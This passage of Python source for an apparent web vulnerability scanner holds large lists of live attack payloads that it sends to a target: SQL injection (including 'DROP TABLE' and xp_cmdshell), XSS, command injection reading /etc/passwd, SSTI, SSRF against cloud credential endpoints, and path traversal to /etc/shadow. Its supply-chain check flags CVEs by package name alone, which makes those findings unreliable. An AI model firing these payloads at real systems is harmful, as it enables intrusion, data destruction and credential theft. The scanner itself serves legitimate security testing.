                (f'https://{name}.blob.core.windows.net', 'Azure Blob'),
            ]:
                try:
                    r = req_lib.get(endpoint, timeout=5)
                    if r.status_code in (200, 403):
                        is_public = r.status_code == 200
                        cloud_data.append({'bucket': name, 'provider': provider, 'public': is_public, 'readable': is_public})
                        if is_public:
                            add_finding('critical', f'Publicly accessible cloud storage: {name}',
                                sub=f'{provider} bucket {name} is publicly accessible', asset=endpoint,
                                cvss='8.5', exploit='PUBLIC', owasp='A01', mitre='T1613')
                            log('err', f'[CLOUD] PUBLIC: {name} on {provider}')
                        else:
                            log('warn', f'[CLOUD] EXISTS (restricted): {name} on {provider}')
                except Exception:
                    pass
    log('ok', f'[CLOUD] Scanned {len(bucket_names)} names — {len(cloud_data)} buckets found')
    with LOCK:
        scan_state['cloud_data'] = cloud_data
    set_progress('cloud', 100)

# ─── SUPPLY CHAIN MODULE ──────────────────────────────────────────────────────
KNWON_VULN_PACKAGES = {
    'lodash': {'cve': 'CVE-2021-23337', 'cvss': '7.4'},
    'axios': {'cve': 'CVE-2023-45857', 'cvss': '7.5'},
    'express': {'cve': 'CVE-2023-3420', 'cvss': '5.3'},
    'django': {'cve': 'CVE-2024-27351', 'cvss': '6.5'},
    'flask': {'cve': 'CVE-2023-30861', 'cvss': '5.3'},
    'nginx': {'cve': 'CVE-2024-24989', 'cvss': '7.5'},
    'apache': {'cve': 'CVE-2023-25690', 'cvss': '6.5'},
    'openssl': {'cve': 'CVE-2023-3817', 'cvss': '5.5'},
    'php': {'cve': 'CVE-2024-2756', 'cvss': '7.5'},
    'mysql': {'cve': 'CVE-2023-21971', 'cvss': '4.9'},
    'redis': {'cve': 'CVE-2023-41056', 'cvss': '6.5'},
    'mongodb': {'cve': 'CVE-2024-1359', 'cvss': '5.3'},
    'tomcat': {'cve': 'CVE-2024-21733', 'cvss': '7.5'},
    'kubernetes': {'cve': 'CVE-2024-3177', 'cvss': '6.5'},
    'docker': {'cve': 'CVE-2024-32473', 'cvss': '4.5'},
}

def run_supplychain_module(target):
    log('info', f'[SUPPLYCHAIN] Checking supply chain vulnerabilities')
    supplychain_data = []
    with LOCK:
        techs = list(scan_state.get('tech_data', {}).get('technologies', []))
    for t in techs:
        name = t.get('name', '').lower()
        if name in KNWON_VULN_PACKAGES:
            vuln = KNWON_VULN_PACKAGES[name]
            entry = {'library': name, 'version': t.get('version', 'unknown'), 'cve': vuln['cve'], 'cvss': vuln['cvss']}
            supplychain_data.append(entry)
            add_finding('medium', f'Vulnerable dependency: {name}',
                sub=f'{vuln["cve"]} (CVSS: {vuln["cvss"]}) affects {name}',
                asset=target, cve=vuln['cve'], cvss=vuln['cvss'], exploit='PUBLIC',
                owasp='A06', mitre='T1190', details=f'Package {name} has known vulnerability {vuln["cve"]}')
    log('ok', f'[SUPPLYCHAIN] Found {len(supplychain_data)} vulnerable dependencies')
    with LOCK:
        scan_state['supplychain_data'] = supplychain_data
    set_progress('supplychain', 100)

# ─── CORS MODULE ───────────────────────────────────────────────────────────────
def run_cors_module(target):
    log('info', f'[CORS] Testing CORS misconfigurations on {target}')
    cors_data = {'cors': [], 'redirects': []}
    test_origins = ['https://evil.com', 'null', 'https://evil.' + target, f'https://{target}.evil.com']
    if REQUESTS_AVAILABLE:
        url = f'https://{target}'
        for origin in test_origins:
            try:
                r = req_lib.get(url, timeout=5, verify=False, headers={'Origin': origin, 'User-Agent': 'Mozilla/5.0'})
                acao = r.headers.get('Access-Control-Allow-Origin', '')
                acc = r.headers.get('Access-Control-Allow-Credentials', '')
                if acao == origin or acao == '*':
                    cors_data['cors'].append({'url': url, 'origin': origin, 'credentials': acc or 'false'})
                    add_finding('high', f'CORS misconfiguration: reflects {origin}',
                        sub=f'Server reflects arbitrary origin {origin} in ACAO header',
                        asset=url, cvss='6.5', owasp='A01', mitre='T1559')
                    log('err', f'[CORS] VULNERABLE: {url} reflects {origin}')
            except Exception:
                pass
        try:
            redirect_check = req_lib.get(f'https://{target}/?redirect=https://evil.com/test',
                timeout=5, verify=False, allow_redirects=True)
            if 'evil.com' in redirect_check.url:
                cors_data['redirects'].append({'url': url, 'param': 'redirect', 'redirects_to': 'https://evil.com/test'})
                add_finding('high', 'Open redirect vulnerability detected',
                    sub=f'Open redirect via redirect parameter on {url}', asset=url,
                    cvss='6.1', exploit='PUBLIC', owasp='A01', mitre='T1559')
                log('err', f'[CORS] Open redirect: {url}/?redirect=...')
        except Exception:
            pass
    log('ok', f'[CORS] Found {len(cors_data["cors"])} misconfigurations, {len(cors_data["redirects"])} open redirects')
    with LOCK:
        scan_state['cors_data'] = cors_data
    set_progress('cors', 100)

# ─── KEV MODULE ────────────────────────────────────────────────────────────────
def run_kev_module(target):
    log('info', f'[KEV] Checking Known Exploited Vulnerabilities')
    kev_data = []
    with LOCK:
        techs = list(scan_state.get('tech_data', {}).get('technologies', []))
    kev_db = [
        {'cve':'CVE-2023-44487','desc':'HTTP/2 Rapid Reset Attack','tech':'nginx,apache','cvss':'7.5'},
        {'cve':'CVE-2021-44228','desc':'Apache Log4j RCE','tech':'log4j,apache','cvss':'10.0'},
        {'cve':'CVE-2023-46604','desc':'Apache ActiveMQ RCE','tech':'activemq','cvss':'10.0'},
        {'cve':'CVE-2023-50164','desc':'Apache Struts RCE','tech':'struts,apache','cvss':'9.8'},
        {'cve':'CVE-2023-46615','desc':'Kaseya Unitrends RCE','tech':'kaseya','cvss':'9.8'},
        {'cve':'CVE-2023-34362','desc':'MOVEit SQL Injection','tech':'moveit','cvss':'9.8'},
        {'cve':'CVE-2023-35078','desc':'Ivanti EPMM Auth Bypass','tech':'ivanti','cvss':'10.0'},
        {'cve':'CVE-2023-2868','desc':'Barracuda ESG RCE','tech':'barracuda','cvss':'9.8'},
        {'cve':'CVE-2023-27997','desc':'FortiOS RCE','tech':'fortinet,fortigate','cvss':'9.8'},
        {'cve':'CVE-2023-34362','desc':'MOVEit Transfer SQLi','tech':'moveit','cvss':'9.8'},
    ]
    for t in techs:
        name = t.get('name', '').lower()
        for kev in kev_db:
            if name in kev['tech'] or any(x in kev['tech'] for x in name.split()):
                kev_data.append({'cve': kev['cve'], 'desc': kev['desc'], 'technology': name})
                add_finding('critical', f'KEV: {kev["cve"]} — {kev["desc"]}',
                    sub=f'Technology {name} is associated with known exploited vulnerability {kev["cve"]}',
                    asset=target, cve=kev['cve'], cvss=kev['cvss'], exploit='PUBLIC',
                    owasp='A06', mitre='T1190')
                log('err', f'[KEV] {kev["cve"]}: {kev["desc"]} (affects {name})')
    log('ok', f'[KEV] Found {len(kev_data)} known exploited vulnerabilities')
    with LOCK:
        scan_state['kev_data'] = kev_data
    set_progress('kev', 100)

# ─── CORRELATION MODULE ────────────────────────────────────────────────────────
def run_correlation_module(target):
    log('info', f'[CORRELATION] Correlating findings for attack chains')
    with LOCK:
        findings = list(scan_state.get('findings', []))
    chains = []
    chain_map = {}
    for f in findings:
        sev = f.get('sev', 'info')
        title = f.get('title', '')
        asset = f.get('asset', '')
        if sev in ('critical', 'high'):
            for kw in ['exposed', 'missing', 'vulnerable', 'open', 'public', 'CORS', 'injection', 'RCE']:
                if kw.lower() in title.lower():
                    key = f'{asset}_{kw}'
                    if key not in chain_map:
                        chain_map[key] = {'id': f'CHAIN-{len(chains)+1}', 'name': f'{kw} on {asset}', 'new_sev': sev, 'findings': []}
                    chain_map[key]['findings'].append(f['id'])
    for v in chain_map.values():
        if len(v['findings']) >= 2:
            chains.append(v)
    log('ok', f'[CORRELATION] Built {len(chains)} correlation chains')
    with LOCK:
        scan_state['correlation_chains'] = chains
    set_progress('correlation', 100)

# ─── VULN SCAN MODULE ──────────────────────────────────────────────────────────
def run_vulnscan_module(target):
    log('info', f'[VULNSCAN] Performing advanced vulnerability scan on {target}')
    vulnscan = {
        'sqli': [], 'xss': [], 'cmdi': [], 'ssrf': [], 'ssti': [], 'xxe': [],
        'open_redirect': [], 'idor': [], 'header_injection': [], 'path_traversal': [],
        'log4shell': [], 'nosqli': [], 'prototype_pollution': [],
        'http_smuggling': [], 'host_injection': [], 'cache_poisoning': [],
        'deserialization': [], 'graphql_injection': [], 'jwt_attacks': [],
        'mass_assignment': [], 'websocket_injection': [], 'ldap_injection': [],
        'xpath_injection': [], 'xxe_advanced': [], 'race_condition': [],
    }
    if not REQUESTS_AVAILABLE:
        log('warn', '[VULNSCAN] requests library not available')
        with LOCK:
            scan_state['vulnscan_data'] = vulnscan
        set_progress('vulnscan', 100)
        return

    base_url = f'https://{target}'
    base_http = f'http://{target}'
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'Connection': 'keep-alive',
    }

    # ═══════════════════════════════════════════════════════════════════════════
    # ADVANCED PAYLOAD DEFINITIONS
    # ═══════════════════════════════════════════════════════════════════════════

    sqli_payloads = [
        # Basic error-based
        "'", '"', "1' OR '1'='1", '1" OR "1"="1', "admin'--", "' OR 1=1#",
        # Union-based
        "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--", "1' UNION SELECT NULL,NULL,NULL--",
        "1 UNION SELECT 1,2,3--", "-1 UNION SELECT 1,@@version,3--",
        # Blind boolean-based
        "1' AND 1=1--", "1' AND 1=2--", "1' AND 'a'='a", "1' AND 'a'='b",
        # Blind time-based
        "1'; WAITFOR DELAY '0:0:5'--", "1' AND SLEEP(5)--", "1' AND pg_sleep(5)--",
        "1'; SELECT SLEEP(5)--", "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        "1; WAITFOR DELAY '0:0:5'--", "1' OR IF(1=1,SLEEP(5),0)--",
        # Stacked queries
        "1'; DROP TABLE test--", "1'; EXEC xp_cmdshell('whoami')--",
        # Error extraction
        "1' AND 1=CONVERT(int,(SELECT @@version))--",
        "1' AND extractvalue(1,concat(0x7e,(SELECT @@version)))--",
        "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        # WAF bypass variants
        "1'/*!50000UNION*//*!50000SELECT*/1,2,3--",
        "1' %55NION %53ELECT 1,2,3--",
        "1' uni%6fn se%6cect 1,2,3--",
        "0x3127204f5220313d31",
        "CHAR(49,39,32,79,82,32,49,61,49)",
        # Second-order
        "admin'--", "' OR ''='", "1' OR '1'='1' /*",
    ]

    sqli_errors = [
        'sql', 'syntax', 'mysql', 'ORA-', 'postgresql', 'sqlite', 'mssql',
        'unclosed quotation', 'ODBC', 'JDBC', 'Warning:', 'Error in query',
        'Microsoft OLE DB', 'SQL Server', 'ORA-01756', 'SQLite3::',
        'pg_query', 'pg_exec', 'valid MySQL result', 'MySqlClient.',
        'com.mysql.jdbc', 'org.postgresql', 'SQLSTATE', 'Division by zero',
        'supplied argument is not a valid MySQL', 'Column count doesn\'t match',
        'unterminated quoted string', 'invalid syntax', 'quoted string not properly terminated',
    ]

    xss_payloads = [
        # Basic reflected
        '<script>alert(1)</script>', '<script>alert(String.fromCharCode(88,83,83))</script>',
        '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
        '"><svg/onload=alert(1)>', "javascript:alert(1)", '<body onload=alert(1)>',
        '<iframe src="javascript:alert(1)">', '<details open ontoggle=alert(1)>',
        '<math><mtext></mtext><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>',
        # Attribute breakout
        '" onmouseover="alert(1)', "' onmouseover='alert(1)",
        '" onfocus="alert(1)" autofocus="', "'-alert(1)-'",
        # Event handlers
        '<input onfocus=alert(1) autofocus>', '<marquee onstart=alert(1)>',
        '<video><source onerror=alert(1)>', '<audio src=x onerror=alert(1)>',
        '<select autofocus onfocus=alert(1)>', '<textarea autofocus onfocus=alert(1)>',
        '<keygen autofocus onfocus=alert(1)>',
        # Template injection
        '{{7*7}}', '${7*7}', '{{constructor.constructor("alert(1)")()}}',
        # Encoded variants
        '%3Cscript%3Ealert(1)%3C/script%3E', '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
        '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
        # SVG variants
        '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
        '<svg><set onbegin=alert(1) attributename=x to=1>',
        # mXSS / DOM clobbering
        '<form><button formaction=javascript:alert(1)>XSS</button></form>',
        '<a href="data:text/html,<script>alert(1)</script>">XSS</a>',
        '<object data="data:text/html,<script>alert(1)</script>">',
    ]

    cmdi_payloads = [
        '; ls', '| whoami', '`id`', '$(whoami)', '; cat /etc/passwd',
        '| ping -c 3 127.0.0.1', '; sleep 5', '| sleep 5', '`sleep 5`',
        '$(sleep 5)', '; sleep 5 #', '| sleep 5 #', '; id', '| id',
        '; type C:\\Windows\\System32\\drivers\\etc\\hosts',
        '& dir', '| dir', '; dir', '&& dir',
        '%0a ls', '%0d%0a ls', ';\tls', '|\tls',
        ';{cat,/etc/passwd}', ';cat</etc/passwd',
        '$(cat /etc/passwd)', '`cat /etc/passwd`',
    ]

    ssti_payloads = [
        # Jinja2 / Twig
        '{{7*7}}', '{{config}}', '{{self.__class__.__mro__}}',
        '{{request.application.__globals__}}',
        '{{lipsum.__globals__["os"].popen("id").read()}}',
        '{{config.items()}}', '{{"".__class__.__mro__[1].__subclasses__()}}',
        # Freemarker / Velocity
        '${7*7}', '#{7*7}', '${{7*7}}',
        '<%= 7*7 %>', '<%- 7*7 %>',
        # Mako
        '<%! import os %>', '${self.module.cache.util.os}',
        # Pebble
        '{{ 7*7 }}', '{{ object.getClass().getProtectionDomain() }}',
        # ERB
        '<%= system("id") %>', '<%= `id` %>',
        # Generic detection
        '${7*0+7}', '{{7+7}}', '#{7+7}',
    ]

    ssrf_payloads = [
        # Internal
        'http://127.0.0.1', 'http://localhost', 'http://0.0.0.0',
        'http://[::1]', 'http://0x7f000001', 'http://2130706433',
        'http://0177.0.0.1', 'http://127.0.0.1:80', 'http://127.0.0.1:443',
        'http://127.0.0.1:22', 'http://127.0.0.1:3306', 'http://127.0.0.1:6379',
        'http://127.0.0.1:8080', 'http://127.0.0.1:9200',
        # Cloud metadata
        'http://169.254.169.254/latest/meta-data/',
        'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        'http://169.254.169.254/computeMetadata/v1/',
        'http://metadata.google.internal/computeMetadata/v1/',
        'http://169.254.169.254/metadata/v1/',
        # Protocol smuggling
        'file:///etc/passwd', 'file:///c:/windows/system32/drivers/etc/hosts',
        'gopher://127.0.0.1:25/', 'gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a',
        'dict://127.0.0.1:6379/info',
        # DNS rebinding
        'http://localtest.me', 'http://spoofed.burpcollaborator.net',
    ]

    redirect_payloads = [
        'https://evil.com', '//evil.com', '/\\evil.com', '///evil.com',
        'https://evil.com%00', 'javascript:alert(1)', 'javascript:document.location="https://evil.com"',
        '/\\\\evil.com', '////evil.com', 'https:evil.com', 'http://evil.com',
        '///evil.com%2f..', 'https://evil.com%09', 'https://evil.com%0d%0a',
        'https://evil.com\\', 'https://evil.com@legitimate.com',
        '//evil.com%09legitimate.com', 'https://evil.com#.legitimate.com',
        'data:text/html,<script>window.location="https://evil.com"</script>',
        '//evil\u200b.com', 'https://evil.com%00legitimate.com',
    ]

    path_traversal_payloads = [
        '../../../etc/passwd', '..\\..\\..\\windows\\system32\\config\\sam',
        '....//....//....//etc/passwd', '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        '..%252f..%252f..%252fetc/passwd', '..%c0%af..%c0%af..%c0%afetc/passwd',
        '..%00/etc/passwd', '/etc/passwd%00.png', '....\\....\\....\\etc\\passwd',
        '..;/..;/..;/etc/passwd', '..%00/..%00/..%00/etc/passwd',
        '....//....//....//etc/passwd%00', '/proc/self/environ', '/proc/self/cmdline',
        'C:\\boot.ini', 'C:\\Windows\\win.ini', '/etc/shadow',
        '..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts',
        '%ef%bc%8f..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd',
    ]

    nosql_payloads = [
        '{"$gt":""}', '{"$ne":""}', '{"$regex":".*"}',
        "true, $where: '1 == 1'", '{"username":{"$gt":""},"password":{"$gt":""}}',
        '{"$gt": -1}', '{"$exists": true}', '{"$where": "1==1"}',
        "'; return true; var a='", '{"$or": [{}]}',
        '{"username":{"$in":["admin","root"]},"password":{"$regex":".*"}}',
    ]

    # New: HTTP Request Smuggling payloads
    http_smuggling_payloads = [
        {'name': 'CL.TE', 'headers': {'Transfer-Encoding': 'chunked', 'Content-Length': '6'},
         'body': '0\r\n\r\nSMUGGLED'},
        {'name': 'TE.CL', 'headers': {'Transfer-Encoding': 'chunked', 'Content-Length': '83'},
         'body': '0\r\n\r\nSMUGGLED'},
        {'name': 'TE.TE', 'headers': {'Transfer-Encoding': 'chunked, chunked', 'Content-Length': '6'},
         'body': '0\r\n\r\nSMUGGLED'},
    ]

    # New: Host header injection payloads
    host_injection_payloads = [
        'evil.com', 'evil.com:80', 'evil.com:443', 'localhost',
        '127.0.0.1', '0.0.0.0', 'internal-service.local',
        'evil.com%0d%0aX-Injected: true', 'evil.com\r\nX-Injected: true',
    ]

    # New: JWT attack payloads
    jwt_attack_types = [
        {'name': 'alg:none', 'header': '{"alg":"none","typ":"JWT"}', 'payload': '{"admin":true}'},
        {'name': 'RS256->HS256', 'header': '{"alg":"HS256","typ":"JWT"}', 'payload': '{"admin":true}'},
    ]

    # New: LDAP injection payloads
    ldap_payloads = [
        '*)(&', '*)(uid=*))(|(uid=*', 'admin)(&)', '*()|&',
        '*)|(objectClass=*', 'admin*)(|(objectClass=*', '*)(uid=*))(|(uid=*',
        'admin)(&(objectClass=*)', '*)(cn=*))(|(cn=*',
    ]

    # New: XPath injection payloads
    xpath_payloads = [
        "' or '1'='1", "' or ''='", "' or 1=1]", "//user[password/password]",
        "' or 1=1 or ''='", "x' or 1=1 or 'x'='y", "' or 'a'='a",
        "'] | //user | //*['", "' or position()=1]", "count(//user)",
    ]

    # New: Mass assignment test fields
    mass_assignment_fields = [
        'admin', 'role', 'is_admin', 'isAdmin', 'user_type', 'access_level',
        'permissions', 'privilege', 'account_type', 'verified', 'active',
        'disabled', 'suspended', 'balance', 'credit', 'discount',
    ]

    # New: Prototype pollution payloads
    proto_payloads = [
        '{"__proto__":{"admin":true}}',
        '{"constructor":{"prototype":{"admin":true}}}',
        '{"__proto__":{"isAdmin":true}}',
        '{"__proto__":{"role":"admin"}}',
    ]

    test_params = [
        'id', 'page', 'file', 'url', 'path', 'query', 'search', 'cat', 'product',
        'user', 'debug', 'name', 'email', 'callback', 'redirect', 'return', 'next',
        'dest', 'destination', 'redir', 'redirect_uri', 'ref', 'uri', 'link', 'host',
        'target', 'ping', 'cmd', 'exec', 'command', 'shell', 'ip', 'domain',
        'template', 'tpl', 'view', 'lang', 'format', 'type', 'sort', 'order',
        'limit', 'offset', 'page_size', 'per_page', 'q', 'input', 'data',
        'token', 'code', 'state', 'scope', 'response_type', 'grant_type',
    ]

    ssrf_params = [
        'url', 'uri', 'link', 'src', 'href', 'dest', 'target', 'ping', 'feed',
        'callback', 'webhook', 'proxy', 'fetch', 'load', 'redirect', 'return',
        'next', 'continue', 'goto', 'checkout_url', 'shop', 'site', 'document',
    ]

    def timed_request(url, timeout=5, method='GET', data=None, extra_headers=None):
        """Make a request and return (response, elapsed_time)"""
        h = {**headers, **(extra_headers or {})}
        start = time.time()
        try:
            if method == 'POST':
                r = req_lib.post(url, timeout=timeout, verify=False, headers=h, data=data, allow_redirects=False)
            else:
                r = req_lib.get(url, timeout=timeout, verify=False, headers=h, allow_redirects=False)
            elapsed = time.time() - start
            return r, elapsed
        except req_lib.exceptions.Timeout:
            return None, timeout
        except Exception:
            return None, time.time() - start

    try:
        # ═══════════════════════════════════════════════════════════════════════
        # 1. ADVANCED SQL INJECTION TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing SQL Injection vectors...')
        # Get baseline response for comparison
        try:
            baseline_r, baseline_time = timed_request(base_url)
            baseline_len = len(baseline_r.text) if baseline_r else 0
        except Exception:
            baseline_len, baseline_time = 0, 0

        for param in test_params[:10]:
            if not scan_state.get('scanning'):
                break

            # Error-based SQLi
            for payload in sqli_payloads[:15]:
                sqli_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(sqli_url)
                    if r:
                        for err in sqli_errors:
                            if err.lower() in r.text.lower():
                                vulnscan['sqli'].append({'url': sqli_url, 'param': param, 'type': 'error-based', 'evidence': f'Error pattern: {err}', 'payload': payload})
                                add_finding('critical', f'SQL Injection (Error-based): {param}',
                                    sub=f'Error-based SQLi on ?{param}= with payload: {payload}', asset=sqli_url,
                                    cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1190',
                                    details=f'Type: Error-based SQL Injection\nPayload: {payload}\nError pattern found: {err}\nURL: {sqli_url}\n\nRemediation: Use parameterized queries/prepared statements. Never concatenate user input into SQL queries.')
                                log('err', f'[VULNSCAN] SQLi on ?{param}= ({err})')
                                break
                except Exception:
                    pass

            # Time-based blind SQLi
            for payload in [p for p in sqli_payloads if 'SLEEP' in p.upper() or 'WAITFOR' in p.upper() or 'pg_sleep' in p.lower()][:3]:
                sqli_url = f'{base_url}/?{param}={payload}'
                try:
                    r, elapsed = timed_request(sqli_url, timeout=10)
                    if elapsed >= 4.5:
                        vulnscan['sqli'].append({'url': sqli_url, 'param': param, 'type': 'time-based blind', 'evidence': f'Response delayed {elapsed:.1f}s', 'payload': payload})
                        add_finding('critical', f'SQL Injection (Time-based Blind): {param}',
                            sub=f'Time-based blind SQLi on ?{param}= - response delayed {elapsed:.1f}s', asset=sqli_url,
                            cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1190',
                            details=f'Type: Time-based Blind SQL Injection\nPayload: {payload}\nResponse time: {elapsed:.1f}s (baseline: {baseline_time:.1f}s)\nURL: {sqli_url}\n\nRemediation: Use parameterized queries/prepared statements.')
                        log('err', f'[VULNSCAN] Time-based SQLi on ?{param}= ({elapsed:.1f}s)')
                        break
                except Exception:
                    pass

            # Boolean-based blind SQLi
            true_url = f'{base_url}/?{param}=1 AND 1=1'
            false_url = f'{base_url}/?{param}=1 AND 1=2'
            try:
                r_true, _ = timed_request(true_url)
                r_false, _ = timed_request(false_url)
                if r_true and r_false:
                    len_diff = abs(len(r_true.text) - len(r_false.text))
                    if len_diff > 100:
                        vulnscan['sqli'].append({'url': true_url, 'param': param, 'type': 'boolean-based blind', 'evidence': f'Length diff: {len_diff}', 'payload': '1 AND 1=1 vs 1 AND 1=2'})
                        add_finding('critical', f'SQL Injection (Boolean-based Blind): {param}',
                            sub=f'Boolean-based blind SQLi on ?{param}=', asset=true_url,
                            cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1190',
                            details=f'Type: Boolean-based Blind SQL Injection\nTrue condition response length: {len(r_true.text)}\nFalse condition response length: {len(r_false.text)}\nDifference: {len_diff} bytes\nURL: {true_url}')
                        log('err', f'[VULNSCAN] Boolean-based SQLi on ?{param}=')
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 2. ADVANCED XSS TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing XSS vectors...')
        for param in test_params[:10]:
            if not scan_state.get('scanning'):
                break

            for payload in xss_payloads[:10]:
                xss_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(xss_url)
                    if r and payload in r.text:
                        # Check if it's actually rendered (not in a script context or encoded)
                        content_type = r.headers.get('content-type', '')
                        if 'text/html' in content_type:
                            vulnscan['xss'].append({'url': xss_url, 'param': param, 'type': 'reflected', 'evidence': 'Payload reflected unencoded', 'payload': payload})
                            add_finding('high', f'Reflected XSS: {param}',
                                sub=f'XSS payload reflected on ?{param}=', asset=xss_url,
                                cvss='6.1', exploit='PUBLIC', owasp='A03', mitre='T1559',
                                details=f'Type: Reflected XSS\nPayload: {payload}\nReflected in HTML response without encoding\nURL: {xss_url}\n\nRemediation: HTML-encode all user input before rendering. Implement Content-Security-Policy.')
                            log('err', f'[VULNSCAN] XSS on ?{param}=')
                            break
                except Exception:
                    pass

            # Test for DOM-based XSS indicators in page source
            try:
                r, _ = timed_request(f'{base_url}/?{param}=INJECTION_TEST')
                if r:
                    dom_sinks = ['document.write(', 'innerHTML', 'outerHTML', 'eval(',
                                 'setTimeout(', 'setInterval(', 'location.hash', 'location.search',
                                 'document.URL', 'document.referrer']
                    for sink in dom_sinks:
                        if sink in r.text:
                            vulnscan['xss'].append({'url': f'{base_url}/?{param}=test', 'param': param, 'type': 'dom-based', 'evidence': f'DOM sink found: {sink}', 'payload': 'N/A'})
                            add_finding('medium', f'Potential DOM-based XSS: {param}',
                                sub=f'DOM sink "{sink}" found in page source', asset=base_url,
                                cvss='5.4', owasp='A03', mitre='T1559',
                                details=f'Type: DOM-based XSS indicator\nSink: {sink}\nParameter: {param}\nManual verification required.')
                            log('warn', f'[VULNSCAN] DOM XSS sink: {sink} on ?{param}=')
                            break
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 3. COMMAND INJECTION TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Command Injection vectors...')
        for param in ['cmd', 'exec', 'command', 'shell', 'ping', 'ip', 'host', 'domain', 'file', 'path', 'url', 'query'][:8]:
            if not scan_state.get('scanning'):
                break

            for payload in cmdi_payloads[:8]:
                cmdi_url = f'{base_url}/?{param}={payload}'
                try:
                    r, elapsed = timed_request(cmdi_url, timeout=10)
                    if r:
                        cmd_indicators = ['root:', 'uid=', 'total ', 'directory of', 'volume serial',
                                          'windows', 'system32', 'drwx', '-rw-', '/bin/', '/usr/']
                        if any(x in r.text.lower() for x in cmd_indicators):
                            vulnscan['cmdi'].append({'url': cmdi_url, 'param': param, 'type': 'output-based', 'evidence': 'Command output detected', 'payload': payload})
                            add_finding('critical', f'Command Injection: {param}',
                                sub=f'OS command injection on ?{param}=', asset=cmdi_url,
                                cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1059',
                                details=f'Type: OS Command Injection\nPayload: {payload}\nCommand output detected in response\nURL: {cmdi_url}\n\nRemediation: Never pass user input to system commands. Use language-native APIs instead.')
                            log('err', f'[VULNSCAN] CMDi on ?{param}=')
                            break
                    # Time-based detection for sleep payloads
                    if 'sleep' in payload.lower() and elapsed >= 4.5:
                        vulnscan['cmdi'].append({'url': cmdi_url, 'param': param, 'type': 'time-based', 'evidence': f'Response delayed {elapsed:.1f}s', 'payload': payload})
                        add_finding('critical', f'Command Injection (Time-based): {param}',
                            sub=f'Time-based CMDi on ?{param}= - delayed {elapsed:.1f}s', asset=cmdi_url,
                            cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1059',
                            details=f'Type: Time-based Command Injection\nPayload: {payload}\nResponse delay: {elapsed:.1f}s\nURL: {cmdi_url}')
                        log('err', f'[VULNSCAN] Time-based CMDi on ?{param}=')
                        break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 4. SSTI TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing SSTI vectors...')
        for param in ['template', 'tpl', 'view', 'page', 'name', 'debug', 'id', 'file'][:6]:
            if not scan_state.get('scanning'):
                break

            for payload in ssti_payloads[:6]:
                ssti_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(ssti_url)
                    if r:
                        # Check for arithmetic evaluation
                        if '{{7*7}}' in payload and '49' in r.text:
                            vulnscan['ssti'].append({'url': ssti_url, 'param': param, 'type': 'arithmetic', 'evidence': 'SSTI confirmed (7*7=49)', 'payload': payload})
                            add_finding('critical', f'SSTI: {param}',
                                sub=f'Server-Side Template Injection on ?{param}=', asset=ssti_url,
                                cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1059',
                                details=f'Type: Server-Side Template Injection\nPayload: {payload}\nTemplate expression evaluated (7*7=49)\nURL: {ssti_url}\n\nRemediation: Never render user input in templates. Use sandboxed template engines.')
                            log('err', f'[VULNSCAN] SSTI on ?{param}=')
                            break
                        if '${7*7}' in payload and '49' in r.text:
                            vulnscan['ssti'].append({'url': ssti_url, 'param': param, 'type': 'arithmetic', 'evidence': 'SSTI confirmed (${7*7}=49)', 'payload': payload})
                            add_finding('critical', f'SSTI: {param}',
                                sub=f'Server-Side Template Injection on ?{param}=', asset=ssti_url,
                                cvss='9.8', exploit='PUBLIC', owasp='A03', mitre='T1059',
                                details=f'Type: Server-Side Template Injection\nPayload: {payload}\nURL: {ssti_url}')
                            log('err', f'[VULNSCAN] SSTI on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 5. SSRF TESTING (Advanced)
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing SSRF vectors...')
        for param in ssrf_params[:8]:
            if not scan_state.get('scanning'):
                break

            for payload in ssrf_payloads[:8]:
                ssrf_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(ssrf_url)
                    if r:
                        ssrf_indicators = [
                            'ami-', 'instance-id', 'root:', 'localhost', '127.0.0.1',
                            'ami-id', 'hostname', 'security-credentials', 'metadata',
                            'ec2', 'iam', 'aws', 'gcp', 'azure',
                        ]
                        if any(x in r.text.lower() for x in ssrf_indicators):
